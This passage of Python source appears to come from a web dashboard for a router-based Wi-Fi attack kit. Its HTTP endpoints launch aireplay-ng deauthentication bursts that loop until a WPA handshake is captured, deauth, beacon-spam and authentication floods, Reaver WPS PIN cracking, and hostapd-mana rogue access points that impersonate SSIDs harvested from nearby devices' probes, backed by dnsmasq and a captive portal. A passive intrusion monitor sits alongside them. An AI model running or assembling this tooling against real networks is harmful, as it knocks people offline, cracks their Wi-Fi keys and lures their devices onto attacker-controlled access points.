                f"  echo \"--- deauth burst $(date) ---\"\n"
                f"  {shlex.join(aireplay_cmd)}\n"
                f"  sleep 8\n"
                f"  if {shlex.join(check_cmd)} < /dev/null 2>/dev/null | grep -q '1 handshake'; then\n"
                f"    echo 'HANDSHAKE CAPTURED'\n"
                f"  fi\n"
                f"done\n"
            )
            cmd = ["sh", "-c", script]
            ok, msg = start_job("deauth", cmd, os.path.join(LOGS_DIR, "deauth.log"))
            return self._send_json({"ok": ok, "message": msg, "capture_file": cap_file})

        if parsed.path == "/api/deauth/stop":
            ok, msg = stop_job("deauth")
            # Tell the caller whether a handshake ever showed up during
            # this run, so the Deauth tab can say so plainly on stop
            # instead of making you go read the log yourself.
            handshake = False
            logfile = os.path.join(LOGS_DIR, "deauth.log")
            if os.path.exists(logfile):
                handshake = any("HANDSHAKE CAPTURED" in line for line in tail_lines(logfile, n=500))
            return self._send_json({"ok": ok, "message": msg, "handshake_captured": handshake})

        if parsed.path == "/api/kto/start":
            # KTO -- flood tools, three modes (one job at a time):
            #   deauth : continuous deauth/disassoc flood (aireplay --deauth 0)
            #   beacon : fake-AP beacon spam           (mdk4 <if> b)
            #   auth   : auth-request flood on a target (mdk4 <if> a -a <bssid>)
            # Beacon/auth need mdk4; deauth uses aireplay-ng (always present).
            mode = body.get("mode", "deauth").strip()
            bssid = body.get("bssid", "").strip()
            channel = body.get("channel", "").strip()
            client = body.get("client", "").strip()
            ssid = body.get("ssid", "").strip()

            if channel and not channel.isdigit():
                return self._send_json({"ok": False, "message": "Channel must be a number."}, status=400)
            if bssid and not MAC_RE.match(bssid):
                return self._send_json({"ok": False, "message": "Target BSSID doesn't look like a MAC address."}, status=400)
            if client and not MAC_RE.match(client):
                return self._send_json({"ok": False, "message": "Client MAC doesn't look like a MAC address."}, status=400)

            # Optional channel lock first (so the flood lands on the target's
            # channel); shlex.join quotes every already-validated value.
            lines = []
            if channel:
                lines.append(shlex.join(["iw", "dev", iface, "set", "channel", channel]))

            if mode == "deauth":
                if not bssid:
                    return self._send_json({"ok": False, "message": "A target BSSID is required for a deauth flood."}, status=400)
                cmd = ["aireplay-ng", "--deauth", "0", "-a", bssid]
                if client:
                    cmd += ["-c", client]
                cmd.append(iface)
                lines.append(shlex.join(cmd))
            elif mode == "beacon":
                # Our own flooder (mdk4 isn't packaged for this target).
                cmd = ["python3", FLOOD_TOOL_SCRIPT, "--iface", iface, "--mode", "beacon"]
                if channel:
                    cmd += ["--channel", channel]
                if ssid:
                    cmd += ["--ssid", ssid]
                lines.append(shlex.join(cmd))
            elif mode == "auth":
                if not bssid:
                    return self._send_json({"ok": False, "message": "A target BSSID is required for an auth flood."}, status=400)
                cmd = ["python3", FLOOD_TOOL_SCRIPT, "--iface", iface, "--mode", "auth", "--bssid", bssid]
                if channel:
                    cmd += ["--channel", channel]
                lines.append(shlex.join(cmd))
            else:
                return self._send_json({"ok": False, "message": f"Unknown flood mode '{mode}'."}, status=400)

            script = "\n".join(lines) + "\n"
            ok, msg = start_job("kto", ["sh", "-c", script], os.path.join(LOGS_DIR, "kto.log"))
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/kto/stop":
            ok, msg = stop_job("kto")
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/wps/start":
            # Reaver needs to know which AP to target (bssid), and
            # optionally which channel to lock to instead of hopping.
            bssid = body.get("bssid", "").strip()
            channel = body.get("channel", "").strip()
            if not bssid:
                return self._send_json({"ok": False, "message": "bssid is required"}, status=400)
            cmd = ["reaver", "-i", iface, "-b", bssid, "-vv"]
            if channel:
                cmd += ["-c", channel]
            ok, msg = start_job("wps", cmd, os.path.join(LOGS_DIR, "wps.log"))
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/wps/stop":
            ok, msg = stop_job("wps")
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/radios/role":
            # Flip one router radio's off/AP/STA role. Independent of
            # /api/uplink/mode below -- flipping a radio to STA doesn't
            # by itself make it the active uplink; you still pick that
            # separately.
            radio = body.get("radio", "").strip()
            role = body.get("role", "").strip()
            ok, msg = set_radio_role(radio, role)
            return self._send_json({"ok": ok, "message": msg}, status=200 if ok else 400)

        if parsed.path == "/api/radios/ap_config":
            # Change a radio's own AP SSID and/or password. Body:
            # {"radio": "radio0"|"radio1", "ssid": "...", "password": "..."}
            # -- empty password means open network.
            radio = body.get("radio", "").strip()
            ssid = body.get("ssid", "").strip()
            password = body.get("password", "")
            if radio not in CONFIG["RADIOS"]:
                return self._send_json({"ok": False, "message": "unknown radio"}, status=400)
            ok, msg = set_ap_config(radio, ssid, password)
            return self._send_json({"ok": ok, "message": msg}, status=200 if ok else 400)

        if parsed.path == "/api/alfa/power":
            # The Alfa's own on/off switch -- separate control from the
            # router radios above (see set_alfa_power()'s docstring for
            # why it's a plain on/off rather than off/AP/STA).
            turn_on = bool(body.get("on"))
            ok, msg = set_alfa_power(turn_on)
            return self._send_json({"ok": ok, "message": msg}, status=200 if ok else 409)

        if parsed.path == "/api/portal/set":
            # Switch the captive portal splash. set_active_portal()
            # only accepts a filename from the PORTALS allow-list that
            # also exists on disk, so the request can't point opennds at
            # an arbitrary file.
            script = body.get("portal", "").strip()
            ok, msg = set_active_portal(script)
            return self._send_json({"ok": ok, "message": msg}, status=200 if ok else 400)

        if parsed.path == "/api/portal/power":
            # Master on/off for the captive portal (opennds). Off lets
            # clients through with no splash at all.
            ok, msg = set_portal_power(bool(body.get("on")))
            return self._send_json({"ok": ok, "message": msg}, status=200 if ok else 400)

        if parsed.path == "/api/dns/logging":
            # Turn client DNS-query logging on/off. Off by default --
            # this is opt-in per demo, not a standing tap.
            ok, msg = set_dns_logging(bool(body.get("on")))
            return self._send_json({"ok": ok, "message": msg}, status=200 if ok else 400)

        if parsed.path == "/api/uplink/scan":
            radio = body.get("radio", "").strip()
            if radio not in CONFIG["RADIOS"]:
                return self._send_json({"ok": False, "message": "unknown radio", "networks": []}, status=400)
            if get_radio_role(radio) != "sta":
                return self._send_json({
                    "ok": False,
                    "message": f"{radio} isn't in STA role -- flip it first",
                    "networks": [],
                })
            return self._send_json({"ok": True, "networks": scan_uplink_networks(radio)})

        if parsed.path == "/api/uplink/connect":
            radio = body.get("radio", "").strip()
            ssid = body.get("ssid", "").strip()
            password = body.get("password", "")
            if radio not in CONFIG["RADIOS"]:
                return self._send_json({"ok": False, "message": "unknown radio"}, status=400)
            if not ssid:
                return self._send_json({"ok": False, "message": "ssid is required"}, status=400)
            if get_radio_role(radio) != "sta":
                return self._send_json({"ok": False, "message": f"{radio} isn't in STA role -- flip it first"})

            section = CONFIG["RADIOS"][radio]["sta_section"]
            # Write the chosen network into that radio's STA wifi-iface
            # section. Open networks get encryption=none and no key;
            # anything with a password gets WPA2-PSK, which covers the
            # overwhelming majority of hotel/conference/home networks.
            run_quiet(["uci", "set", f"wireless.{section}.ssid={ssid}"])
            if password:
                run_quiet(["uci", "set", f"wireless.{section}.encryption=psk2"])
                run_quiet(["uci", "set", f"wireless.{section}.key={password}"])
            else:
                run_quiet(["uci", "set", f"wireless.{section}.encryption=none"])
            run_quiet(["uci", "commit", "wireless"])

            # Reload the radio with the new SSID/key, then bring that
            # radio's own logical network up so it actually requests a
            # DHCP lease. This does NOT touch "wan" or the other radio
            # -- call /api/uplink/mode separately to make this radio's
            # network the active default route.
            run_quiet(["wifi", "reload"])
            run_quiet(["ifup", CONFIG["RADIOS"][radio]["network"]])

            return self._send_json({"ok": True, "message": f"attempting connection to {ssid} on {radio}"})

        if parsed.path == "/api/uplink/mode":
            # Switches which uplink is the active default route: "wan",
            # or a radio name ("radio0"/"radio1"). Always brings every
            # OTHER uplink-capable interface down first -- running more
            # than one at once just means them racing for the default
            # route. Picking a radio here does NOT flip its role for
            # you -- it has to already be in STA role (via
            # /api/radios/role) or there's nothing to bring up.
            mode = body.get("mode", "").strip()
            wifi_networks = [cfg["network"] for cfg in CONFIG["RADIOS"].values()]

            if mode == "wan":
                for net in wifi_networks:
                    run_quiet(["ifdown", net])
                run_quiet(["ifup", "wan"])
            elif mode in CONFIG["RADIOS"]:
                if get_radio_role(mode) != "sta":
                    return self._send_json({
                        "ok": False,
                        "message": f"{mode} isn't in STA role yet -- flip it first",
                    })
                run_quiet(["ifdown", "wan"])
                for net in wifi_networks:
                    if net != CONFIG["RADIOS"][mode]["network"]:
                        run_quiet(["ifdown", net])
                run_quiet(["ifup", CONFIG["RADIOS"][mode]["network"]])
            else:
                return self._send_json({"ok": False, "message": "mode must be 'wan' or a radio name"}, status=400)

            return self._send_json({"ok": True, "message": f"switched to {mode}"})

        if parsed.path == "/api/mana/start":
            global _mana_conf_path
            # ensure_monitor_iface() (top of do_POST) already confirmed
            # the Alfa is present via iface_dependent_paths above. Now
            # create mana's own AP-mode interface -- separate from mon0,
            # so Recon/Capture/WPS keep working on mon0 untouched.
            mana_iface = ensure_mana_iface()
            if mana_iface is None:
                message = (
                    "Alfa radio is turned off -- turn it back on from the Uplink tab first."
                    if is_alfa_disabled() else
                    "Alfa not detected -- couldn't create mana0."
                )
                return self._send_json({"ok": False, "message": message}, status=503)

            # Config path is optional in the request body; defaults to
            # the sample conf dropped in /etc/hostapd-mana/.
            conf_path = body.get("config", "/mnt/data/approot/etc/hostapd-mana/mana-sample.conf").strip()
            if not os.path.exists(conf_path):
                return self._send_json({
                    "ok": False,
                    "message": f"config not found: {conf_path}",
                }, status=400)

            # Make sure the log-output directory the conf's
            # mana_outfile= points at actually exists before we launch.
            os.makedirs(os.path.join(CONFIG["DATA_DIR"], "mana"), exist_ok=True)

            # Remember this path -- Reload and the probed-clients table
            # (/api/mana/probed, which reads THIS file's mana_outfile=
            # line) both need to know which config is actually live.
            _mana_conf_path = conf_path

            # Patch in whatever SSID pool / MAC filters are currently
            # saved on the dashboard BEFORE hostapd-mana reads this
            # file. If nothing's saved (pool empty, filters "off"),
            # this is a no-op and mana behaves exactly as it always
            # did -- respond to every SSID, no MAC filtering.
            apply_mana_directives(conf_path)

            cmd = ["hostapd-mana", conf_path]
            ok, msg = start_job("mana", cmd, os.path.join(LOGS_DIR, "mana.log"))
            return self._send_json({"ok": ok, "message": msg, "iface": mana_iface})

        if parsed.path == "/api/mana/stop":
            ok, msg = stop_job("mana")
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/mana/reload":
            # Stop + start again with the SAME config path it was last
            # running with -- mirrors /api/mana_dns/reload below. Lets
            # you edit mana-sample.conf by hand (new SSIDs, allowed-MACs
            # list, etc.) and pick the change up with one click.
            if not job_status("mana")["running"]:
                return self._send_json({
                    "ok": False,
                    "message": "mana isn't running -- nothing to reload.",
                }, status=400)
            stop_job("mana")
            # Re-apply the current pool/filter settings too, in case
            # they were changed on the dashboard since mana last
            # started (this is exactly what "Reload" is for).
            apply_mana_directives(_mana_conf_path)
            cmd = ["hostapd-mana", _mana_conf_path]
            ok, msg = start_job("mana", cmd, os.path.join(LOGS_DIR, "mana.log"))
            return self._send_json({"ok": ok, "message": f"reloaded: {msg}"})

        # ---- Mana SSID Pool ----
        # A curated whitelist of SSIDs for mana to impersonate, instead
        # of the hostapd-mana default of "respond to literally every
        # SSID any nearby device probes for." Saved to disk immediately;
        # doesn't take effect on an already-running mana until the next
        # Start or Reload (both call apply_mana_directives() above).

        if parsed.path == "/api/mana/pool/add":
            ssid = (body.get("ssid") or "").strip()
            if not ssid:
                return self._send_json({"ok": False, "message": "ssid is required"}, status=400)
            pool = read_list_file(MANA_SSID_POOL_FILE)
            pool.append(ssid)
            write_list_file(MANA_SSID_POOL_FILE, pool)
            return self._send_json({"ok": True, "ssids": read_list_file(MANA_SSID_POOL_FILE)})

        if parsed.path == "/api/mana/pool/remove":
            ssid = (body.get("ssid") or "").strip()
            pool = [s for s in read_list_file(MANA_SSID_POOL_FILE) if s != ssid]
            write_list_file(MANA_SSID_POOL_FILE, pool)
            return self._send_json({"ok": True, "ssids": pool})

        if parsed.path == "/api/mana/pool/capture":
            # One-click harvest: pulls every ESSID currently visible in
            # the latest recon scan AND every ESSID mana has already
            # seen a client probe for, then adds anything new to the
            # pool. Lets you build a pool from what's actually around
            # you instead of typing SSIDs in by hand.
            harvested = set()
            csv_path = find_latest_recon_csv()
            if csv_path:
                for ap in parse_recon_aps(csv_path):
                    if ap["essid"]:
                        harvested.add(ap["essid"])
            outfile_path = get_mana_outfile_path(_mana_conf_path)
            for probe in parse_mana_probed(outfile_path):
                if probe["ssid"]:
                    harvested.add(probe["ssid"])
            pool = read_list_file(MANA_SSID_POOL_FILE)
            added = [s for s in harvested if s not in pool]
            pool.extend(added)
            write_list_file(MANA_SSID_POOL_FILE, pool)
            return self._send_json({"ok": True, "added": added, "ssids": pool})

        # ---- Mana Client Filters ----
        # Allow/deny list of client MACs mana will respond to at all
        # (mana_macacl=1 makes this suppress even probe responses, not
        # just association -- see apply_mana_directives() for exactly
        # which hostapd-mana directives this maps to).

        if parsed.path == "/api/mana/filters/mode":
            mode = (body.get("mode") or "").strip()
            if mode not in ("off", "allow", "deny"):
                return self._send_json({"ok": False, "message": "mode must be 'off', 'allow', or 'deny'"}, status=400)
            filters = load_mana_filters()
            filters["mode"] = mode
            save_mana_filters(filters)
            return self._send_json({"ok": True, "filters": filters})

        if parsed.path == "/api/mana/filters/add":
            mac = (body.get("mac") or "").strip()
            if not MAC_RE.match(mac):
                return self._send_json({"ok": False, "message": "mac must look like AA:BB:CC:DD:EE:FF"}, status=400)
            filters = load_mana_filters()
            if mac not in filters["macs"]:
                filters["macs"].append(mac)
            save_mana_filters(filters)
            return self._send_json({"ok": True, "filters": filters})

        if parsed.path == "/api/mana/filters/remove":
            mac = (body.get("mac") or "").strip()
            filters = load_mana_filters()
            filters["macs"] = [m for m in filters["macs"] if m != mac]
            save_mana_filters(filters)
            return self._send_json({"ok": True, "filters": filters})

        # ---- WIDS (Wireless Intrusion Detection) ----
        # Starts wids_monitor.py (a separate, standalone script -- see
        # its own docstring) as a background job, same start_job()/
        # stop_job() mechanism as every other feature on this
        # dashboard. It's entirely passive: it only ever LISTENS on
        # the monitor interface, never transmits -- see the big
        # comment at the top of wids_monitor.py if that needs
        # double-checking.

        if parsed.path == "/api/wids/start":
            # Optional tuning knobs, both with sane defaults so a
            # plain "Start" click with no body works fine.
            window = body.get("window", 5)
            threshold = body.get("deauth_threshold", 20)
            try:
                window = float(window)
                threshold = int(threshold)
            except (TypeError, ValueError):
                return self._send_json({"ok": False, "message": "window/deauth_threshold must be numbers"}, status=400)

            cmd = [
                "python3", "-u", WIDS_MONITOR_SCRIPT,
                "--iface", iface,
                "--recon-dir", CAPTURES_DIR,
                "--known-file", KNOWN_NETWORKS_FILE,
                "--window", str(window),
                "--deauth-threshold", str(threshold),
                "--csa-file", CSA_LOG,
                "--csa-mode-file", CSA_MODE_FILE,
            ]
            ok, msg = start_job("wids", cmd, os.path.join(LOGS_DIR, "wids.log"))
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/wids/stop":
            ok, msg = stop_job("wids")
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/wids/known/add":
            ssid = (body.get("ssid") or "").strip()
            bssid = (body.get("bssid") or "").strip()
            privacy = (body.get("privacy") or "").strip()  # optional -- enables downgrade detection for this entry
            if not ssid:
                return self._send_json({"ok": False, "message": "ssid is required"}, status=400)
            if not MAC_RE.match(bssid):
                return self._send_json({"ok": False, "message": "bssid must look like AA:BB:CC:DD:EE:FF"}, status=400)
            networks = load_known_networks()
            # Replace any existing entry for this exact (ssid, bssid) pair
            # rather than piling up duplicates if "privacy" gets edited later.
            networks = [n for n in networks if not (n["ssid"] == ssid and n["bssid"].upper() == bssid.upper())]
            entry = {"ssid": ssid, "bssid": bssid}
            if privacy:
                entry["privacy"] = privacy
            networks.append(entry)
            save_known_networks(networks)
            return self._send_json({"ok": True, "networks": networks})

        if parsed.path == "/api/wids/known/remove":
            ssid = (body.get("ssid") or "").strip()
            bssid = (body.get("bssid") or "").strip()
            networks = load_known_networks()
            networks = [n for n in networks if not (n["ssid"] == ssid and n["bssid"].upper() == bssid.upper())]
            save_known_networks(networks)
            return self._send_json({"ok": True, "networks": networks})

        if parsed.path == "/api/wids/known/capture":
            # One-click bootstrap: trust everything currently visible
            # in the latest Recon scan. Meant for "I'm standing in my
            # own home/office right now" -- review the list afterward
            # and remove anything that shouldn't be trusted.
            csv_path = find_latest_recon_csv()
            added = []
            if csv_path:
                networks = load_known_networks()
                existing = {(n["ssid"], n["bssid"].upper()) for n in networks}
                for ap in parse_recon_aps(csv_path):
                    if not ap["essid"]:
                        continue  # hidden SSID -- nothing to key the baseline on
                    key = (ap["essid"], ap["bssid"].upper())
                    if key not in existing:
                        entry = {"ssid": ap["essid"], "bssid": ap["bssid"]}
                        if ap["privacy"]:
                            entry["privacy"] = ap["privacy"]
                        networks.append(entry)
                        existing.add(key)
                        added.append(entry)
                save_known_networks(networks)
            return self._send_json({"ok": True, "added": added, "networks": load_known_networks()})

        # ---- Locate: live RSSI meter for one MAC ----
        # The ham-radio fox-hunt technique -- walk around and watch a
        # single signal-strength number, no multi-antenna hardware or
        # triangulation involved. Entirely passive, exactly like WIDS
        # itself: wids_monitor.py's --locate mode only ever listens.

        if parsed.path == "/api/locate/start":
            mac = (body.get("mac") or "").strip()
            # "deauth" restricts readings to just deauth/disassoc frames
            # from this MAC -- see locate_loop()'s docstring in
            # wids_monitor.py for why that matters when the target is a
            # spoofed BSSID rather than a device's own real address.
            filter_mode = body.get("filter", "any")
            if not MAC_RE.match(mac):
                return self._send_json({"ok": False, "message": "mac must look like AA:BB:CC:DD:EE:FF"}, status=400)
            if filter_mode not in ("any", "deauth"):
                return self._send_json({"ok": False, "message": "filter must be 'any' or 'deauth'"}, status=400)

            cmd = [
                "python3", "-u", WIDS_MONITOR_SCRIPT,
                "--iface", iface,
                "--recon-dir", CAPTURES_DIR,
                "--known-file", KNOWN_NETWORKS_FILE,
                "--locate", mac,
                "--locate-filter", filter_mode,
            ]
            ok, msg = start_job("locate", cmd, os.path.join(LOGS_DIR, "locate.log"))
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/locate/stop":
            ok, msg = stop_job("locate")
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/mana_dns/start":
            global _mana_dns_conf_path
            # A DHCP/DNS server with no AP behind it has nothing to serve
            # -- gate explicitly on mana actually running, rather than
            # silently starting into a no-op state.
            if not job_status("mana")["running"]:
                return self._send_json({
                    "ok": False,
                    "message": "start mana first (Mana tab) -- mana_dns needs mana0 actually broadcasting.",
                }, status=400)

            # Re-assert mana0's IP in case mana was started some other
            # way (defensive, cheap, idempotent).
            ensure_mana_iface()

            conf_path = body.get(
                "config",
                "/mnt/data/kitsune-dashboard/dnsmasq/dnsmasq-mana-sample.conf",
            ).strip()
            if not os.path.exists(conf_path):
                return self._send_json({
                    "ok": False,
                    "message": f"config not found: {conf_path}",
                }, status=400)

            # dnsmasq's log-facility= in the conf points here -- make
            # sure it exists before dnsmasq tries to open it.
            os.makedirs(os.path.join(CONFIG["DATA_DIR"], "dnsmasq"), exist_ok=True)

            # Remember this path -- Reload and the Active-rules panel
            # both need to know which file is actually live.
            _mana_dns_conf_path = conf_path

            # --no-daemon keeps it in the foreground so start_job's
            # process-group-based stop_job() can actually find and
            # signal it, same as every other job here.
            cmd = ["dnsmasq", f"--conf-file={conf_path}", "--no-daemon"]
            ok, msg = start_job("mana_dns", cmd, os.path.join(LOGS_DIR, "mana_dns.log"))
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/mana_dns/stop":
            ok, msg = stop_job("mana_dns")
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/mana_dns/reload":
            # Stop + start again with the SAME config path it was last
            # running with -- this is what lets you edit the file by
            # hand and pick the change up with one click, without the
            # dashboard ever accepting new rules directly itself.
            if not job_status("mana_dns")["running"]:
                return self._send_json({
                    "ok": False,
                    "message": "mana_dns isn't running -- nothing to reload.",
                }, status=400)
            stop_job("mana_dns")
            cmd = ["dnsmasq", f"--conf-file={_mana_dns_conf_path}", "--no-daemon"]
            ok, msg = start_job("mana_dns", cmd, os.path.join(LOGS_DIR, "mana_dns.log"))
            return self._send_json({"ok": ok, "message": f"reloaded: {msg}"})

        if parsed.path == "/api/monitor/enable":
            return self._send_json({
                "ok": True,
                "message": f"monitor interface ready: {iface}",
            })

        if parsed.path == "/api/system/reboot":
            # Run the actual reboot after a short delay, in its own
            # thread, so this HTTP response has time to reach the
            # browser before the box goes down -- otherwise the
            # connection just drops mid-response and the button looks
            # broken even though it worked.
            threading.Thread(target=_delayed_system_cmd, args=(["reboot"],), daemon=True).start()
            return self._send_json({"ok": True, "message": "Rebooting now..."})

        if parsed.path == "/api/system/shutdown":
            threading.Thread(target=_delayed_system_cmd, args=(["poweroff"],), daemon=True).start()
            return self._send_json({"ok": True, "message": "Shutting down now..."})

        if parsed.path == "/api/session/export":
            # Builds the zip synchronously -- it's just reading a CSV
            # already on disk and copying a handful of files, so this
            # finishes in well under a second even with a lot of
            # captures sitting in CAPTURES_DIR.
            zip_path = build_session_report()
            return self._send_json({
                "ok": True,
                "file": os.path.basename(zip_path),
                "size_kb": round(os.path.getsize(zip_path) / 1024, 1),
            })

        if parsed.path == "/api/captures/delete":
            # Same basename-only safety as the download endpoint above
            # -- the request body can only ever name a file that's
            # already sitting directly inside CAPTURES_DIR, never
            # anything above or outside it.
            requested = body.get("name", "")
            safe_name = os.path.basename(requested)
            full_path = os.path.join(CAPTURES_DIR, safe_name)
            if not safe_name or not os.path.isfile(full_path):
                return self._send_json({"ok": False, "message": "capture not found"}, status=404)
            os.remove(full_path)
            return self._send_json({"ok": True, "message": f"Deleted {safe_name}"})

        if parsed.path == "/api/recon/history/clear":
            clear_recon_history()
            return self._send_json({"ok": True, "message": "Seen-before history cleared."})

        if parsed.path == "/api/auth/change_password":
            old_password = body.get("old_password", "")
            new_password = body.get("new_password", "")
            if not _check_credentials(_AUTH["user"], old_password):
                return self._send_json({"ok": False, "message": "current password is wrong"}, status=403)
            if len(new_password) < 8:
                return self._send_json({
                    "ok": False,
                    "message": "new password must be at least 8 characters",
                }, status=400)
            _set_password(new_password)
            return self._send_json({"ok": True, "message": "password changed"})

        self._send_json({"ok": False, "message": "unknown endpoint"}, status=404)

    # Quiets the default per-request console logging so the terminal
    # you launched this from isn't flooded. Comment out to debug.
    def log_message(self, format, *args):
        pass


# ------------------------------------------------------------------------
# ENTRY POINT
# ------------------------------------------------------------------------
if __name__ == "__main__":
    # ThreadingHTTPServer (vs plain HTTPServer) handles each request on
    # its own thread, which matters because /api/status might come in
    # while a start/stop for a long job is being processed elsewhere.
    server = http.server.ThreadingHTTPServer(("0.0.0.0", CONFIG["PORT"]), DashboardHandler)
    print(f"Kitsune dashboard running on http://0.0.0.0:{CONFIG['PORT']}/")
    print(f"serving frontend from {WWW_DIR}")
    print(f"monitor interface configured as: {CONFIG['MONITOR_IFACE']}  (change in CONFIG if wrong)")

    # Try to get the Alfa's monitor interface ready immediately at
    # startup, in case it's already plugged in by the time the
    # dashboard starts -- this means opening the dashboard after a
    # reboot can show mon0 already there, no need to click "Enable
    # monitor mode" or start a job first. If the Alfa isn't plugged
    # in yet, this just quietly returns None; every relevant request
    # still retries this on its own (see do_POST / ensure_monitor_iface).
    startup_iface = ensure_monitor_iface()
    print(f"monitor interface at startup: {startup_iface or 'not found (Alfa not detected yet)'}")

    # Background LED sync -- keeps the front-panel wps/mana/activity
    # lights honest even if a job dies some way other than the Stop
    # button (see sync_leds()'s docstring). daemon=True so this thread
    # never blocks the process from exiting.
    threading.Thread(target=_led_sync_loop, daemon=True).start()

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nshutting down.")
        server.shutdown()
